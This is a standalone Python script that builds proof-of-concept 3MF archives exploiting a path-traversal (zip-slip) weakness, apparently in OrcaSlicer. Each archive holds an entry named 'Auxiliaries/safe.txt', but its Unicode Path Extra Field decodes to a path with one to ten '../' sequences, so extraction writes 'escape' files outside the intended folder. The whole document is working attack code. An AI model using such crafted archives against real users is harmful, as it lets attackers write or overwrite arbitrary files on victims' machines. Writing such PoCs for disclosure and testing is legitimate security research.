#!/usr/bin/env python3

import os
import struct
import sys
import zipfile
import zlib
from pathlib import Path


def build_extra(safe_name: str, decoded_name: str) -> bytes:
    crc = zlib.crc32(safe_name.encode()) & 0xFFFFFFFF
    payload = decoded_name.encode()
    # 0x7075 Unicode Path Extra Field + a trailing empty field so Orca's decoder accepts it.
    return (
        struct.pack("<HHB", 0x7075, 5 + len(payload), 1)
        + struct.pack("<I", crc)
        + payload
        + struct.pack("<HH", 0xFFFF, 0)
    )


def generate_one(base_3mf: Path, out_path: Path, escape_count: int) -> None:
    safe_name = "Auxiliaries/safe.txt"
    decoded_name = "Auxiliaries/" + ("../" * escape_count) + f"escape{escape_count}.txt"
    extra = build_extra(safe_name, decoded_name)

    zi = zipfile.ZipInfo(safe_name)
    zi.compress_type = zipfile.ZIP_DEFLATED
    zi.extra = extra
    zi.flag_bits = 0

    with zipfile.ZipFile(base_3mf, "r") as zin, zipfile.ZipFile(
        out_path, "w", compression=zipfile.ZIP_DEFLATED, allowZip64=True
    ) as zout:
        for info in zin.infolist():
            zout.writestr(info, zin.read(info.filename))
        zout.writestr(zi, f"owned-by-unicode-extra-field-escape{escape_count}".encode())


def main() -> int:
    if len(sys.argv) != 3:
        print(f"usage: {sys.argv[0]} <base.3mf> <out_dir>", file=sys.stderr)
        return 1

    base_3mf = Path(sys.argv[1])
    out_dir = Path(sys.argv[2])
    out_dir.mkdir(parents=True, exist_ok=True)

    for escape_count in range(1, 11):
        out_path = out_dir / f"orca_unicode_aux_escape{escape_count}.3mf"
        generate_one(base_3mf, out_path, escape_count)
        print(f"created {out_path}")

    return 0


if __name__ == "__main__":
    raise SystemExit(main())
